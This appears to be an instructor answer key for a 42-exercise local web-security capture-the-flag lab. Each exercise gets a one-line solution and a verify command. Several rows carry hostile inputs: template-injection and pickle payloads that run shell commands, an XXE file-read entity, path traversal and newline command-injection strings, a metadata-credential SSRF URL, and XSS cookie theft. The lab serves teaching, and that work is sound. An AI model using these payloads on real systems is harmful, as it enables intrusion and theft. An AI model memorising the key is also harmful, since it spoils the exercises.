# Web Exercises: Answer Key (instructors / after solving)

Verification for every exercise: `cd LAB/web-lab && python3 run_all.py NN` must print `PASS` (it runs the reference solve and compares the flag). Expected flags are in `LAB/web-lab/flags.py`.

| # | Exercise | Solution summary | Full walkthrough | Verify |
|---|---|---|---|---|
| W01 | Hidden portal | robots.txt lists /staging-portal-7f3a/; visit it. | [chapter 01 §F](../../KNOWLEDGE/Web/01-website-structure-discovery.md) | `python3 run_all.py 01` |
| W02 | Protected backups | /backup/ is 403; /backup/db.sql.bak is readable. | [chapter 02 §F](../../KNOWLEDGE/Web/02-directory-and-file-discovery.md) | `python3 run_all.py 02` |
| W03 | QA sign-off | Comment leaks QA creds; display:none div holds the flag. | [chapter 03 §F](../../KNOWLEDGE/Web/03-source-code-inspection.md) | `python3 run_all.py 03` |
| W04 | Debug disabled | Reverse + base64 gives /api/internal/debug; char codes give header X-Debug-Key: dbg-2026. | [chapter 04 §F](../../KNOWLEDGE/Web/04-javascript-analysis.md) | `python3 run_all.py 04` |
| W05 | Undocumented | status lists v2-beta; /api/v2-beta/ lists admin/export. | [chapter 05 §F](../../KNOWLEDGE/Web/05-api-discovery.md) | `python3 run_all.py 05` |
| W06 | Internal gate | X-Forwarded-For: 10.x opens it; OPTIONS shows DEBUG; send DEBUG. | [chapter 06 §F](../../KNOWLEDGE/Web/06-http-request-and-response-analysis.md) | `python3 run_all.py 06` |
| W07 | Cookie jar | base64 JSON, unsigned; set is_admin true. | [chapter 07 §F](../../KNOWLEDGE/Web/07-cookie-and-session-analysis.md) | `python3 run_all.py 07` |
| W08 | Catalogue search | 3 columns; sqlite_master → secrets table. | [chapter 08 §F](../../KNOWLEDGE/Web/08-sql-injection.md) | `python3 run_all.py 08` |
| W09 | Username checker | admin' AND (cond)-- -; extract (SELECT secret FROM vault). | [chapter 09 §F](../../KNOWLEDGE/Web/09-blind-sql-injection.md) | `python3 run_all.py 09` |
| W10 | Nickname | " autofocus onfocus=… breaks out; exfil cookie via /bot/visit?demo=10. | [chapter 10 §F](../../KNOWLEDGE/Web/10-cross-site-scripting.md) | `python3 run_all.py 10` |
| W11 | Guestbook | Unescaped <script> exfiltrates admin_token (demo=11). | [chapter 11 §F](../../KNOWLEDGE/Web/11-stored-xss.md) | `python3 run_all.py 11` |
| W12 | Search filter | <img src=x onerror=…> via bot demo=12. | [chapter 12 §F](../../KNOWLEDGE/Web/12-reflected-xss.md) | `python3 run_all.py 12` |
| W13 | Greeting | #<img src=x onerror=…> with bot demo=13. | [chapter 13 §F](../../KNOWLEDGE/Web/13-dom-based-xss.md) | `python3 run_all.py 13` |
| W14 | Bank transfer | Form on localhost:5001 posts to localhost:5000 (same site); bot demo=14. | [chapter 14 §F](../../KNOWLEDGE/Web/14-cross-site-request-forgery.md) | `python3 run_all.py 14` |
| W15 | Link preview | http://127.1:5002/latest/meta-data/iam/security-credentials/web-role | [chapter 15 §F](../../KNOWLEDGE/Web/15-server-side-request-forgery.md) | `python3 run_all.py 15` |
| W16 | Page loader | php://filter/convert.base64-encode/resource=config | [chapter 16 §F](../../KNOWLEDGE/Web/16-local-file-inclusion.md) | `python3 run_all.py 16` |
| W17 | Remote skins | Host PHP that reads dirname(SCRIPT_FILENAME)/rfi_flag.txt. | [chapter 17 §F](../../KNOWLEDGE/Web/17-remote-file-inclusion.md) | `python3 run_all.py 17` |
| W18 | Report download | ....//....//secret/traversal_flag.txt | [chapter 18 §F](../../KNOWLEDGE/Web/18-path-traversal.md) | `python3 run_all.py 18` |
| W19 | Avatar upload | .phtml with Content-Type image/png, then fetch /uploads/x.phtml | [chapter 19 §F](../../KNOWLEDGE/Web/19-file-upload-vulnerabilities.md) | `python3 run_all.py 19` |
| W20 | DNS lookup | %0a newline separator → cat flag.txt | [chapter 20 §F](../../KNOWLEDGE/Web/20-command-injection.md) | `python3 run_all.py 20` |
| W21 | Greeting card | {{cycler.__init__.__globals__.os.popen('cat secret/ssti_flag.txt').read()}} | [chapter 21 §F](../../KNOWLEDGE/Web/21-server-side-template-injection.md) | `python3 run_all.py 21` |
| W22 | XML import | <!ENTITY x SYSTEM "file:///…/secret/xxe_flag.txt"> in <name> | [chapter 22 §F](../../KNOWLEDGE/Web/22-xml-external-entity-injection.md) | `python3 run_all.py 22` |
| W23 | Theme prefs | Pickle with __reduce__ → subprocess.check_output(['cat','secret/deser_flag.txt']) | [chapter 23 §F](../../KNOWLEDGE/Web/23-insecure-deserialization.md) | `python3 run_all.py 23` |
| W24 | SSO admin | {"username":"admin","password":null} | [chapter 24 §F](../../KNOWLEDGE/Web/24-authentication-bypass.md) | `python3 run_all.py 24` |
| W25 | Hidden button | /bac/admin/report only checks login. | [chapter 25 §F](../../KNOWLEDGE/Web/25-broken-access-control.md) | `python3 run_all.py 25` |
| W26 | Private notes | Enumerate 1–20; note 1 is admin's. | [chapter 26 §F](../../KNOWLEDGE/Web/26-idor.md) | `python3 run_all.py 26` |
| W27 | Signed tokens | Secret 'sunshine'; forge role=admin. | [chapter 27 §F](../../KNOWLEDGE/Web/27-jwt-vulnerabilities.md) | `python3 run_all.py 27` |
| W28 | Support link | Fix SID, victim logs in, reuse SID. | [chapter 28 §F](../../KNOWLEDGE/Web/28-session-fixation.md) | `python3 run_all.py 28` |
| W29 | Forgot password | md5('admin@lab.test'+ts) for ts in [t0-2, t1+2]. | [chapter 29 §F](../../KNOWLEDGE/Web/29-password-reset-weaknesses.md) | `python3 run_all.py 29` |
| W30 | Welcome bonus | 10 parallel redemptions → balance ≥ 50. | [chapter 30 §F](../../KNOWLEDGE/Web/30-race-conditions.md) | `python3 run_all.py 30` |
| W31 | Profile merge | {"__proto__":{"isAdmin":true}} then GET /api/admin | [chapter 31 §F](../../KNOWLEDGE/Web/31-prototype-pollution.md) | `python3 run_all.py 31` |
| W32 | Edge proxy | CL covers 0-chunk + 'GET /admin…X-Ignore: '; follow-up GET /. | [chapter 32 §F](../../KNOWLEDGE/Web/32-http-request-smuggling.md) | `python3 run_all.py 32` |
| W33 | Fast homepage | X-Forwarded-Host: localhost:5001/page; host /page/static/analytics.js; bot demo=33. | [chapter 33 §F](../../KNOWLEDGE/Web/33-cache-poisoning.md) | `python3 run_all.py 33` |
| W34 | Partner API | fetch(credentials:'include') from localhost:5001; bot demo=34. | [chapter 34 §F](../../KNOWLEDGE/Web/34-cors-misconfiguration.md) | `python3 run_all.py 34` |
| W35 | GraphQL profile | user(id:1){internalNote} | [chapter 35 §F](../../KNOWLEDGE/Web/35-graphql-vulnerabilities.md) | `python3 run_all.py 35` |
| W36 | Live chat | {"action":"history","room":"admins"} | [chapter 36 §F](../../KNOWLEDGE/Web/36-websocket-vulnerabilities.md) | `python3 run_all.py 36` |
| W37 | LabID SSO | redirect_uri=http://localhost:5001/collect; bot demo=37; redeem code at client callback. | [chapter 37 §F](../../KNOWLEDGE/Web/37-oauth-weaknesses.md) | `python3 run_all.py 37` |
| W38 | Profile update | PATCH {"role":"admin"} | [chapter 38 §F](../../KNOWLEDGE/Web/38-api-authorization-flaws.md) | `python3 run_all.py 38` |
| W39 | Sticker shop | qty=-200 then buy flag. | [chapter 39 §F](../../KNOWLEDGE/Web/39-business-logic-vulnerabilities.md) | `python3 run_all.py 39` |
| W40 | Short tokens | token= (empty) | [chapter 40 §F](../../KNOWLEDGE/Web/40-source-code-review.md) | `python3 run_all.py 40` |
| W41 | Git deploy | Dump; git log -p settings.py. | [chapter 41 §F](../../KNOWLEDGE/Web/41-container-and-deployment-misconfiguration.md) | `python3 run_all.py 41` |
| W42 | Encrypted session | Flip IV[5..9]. | [chapter 42 §F](../../KNOWLEDGE/Web/42-web-cryptography-mistakes.md) | `python3 run_all.py 42` |
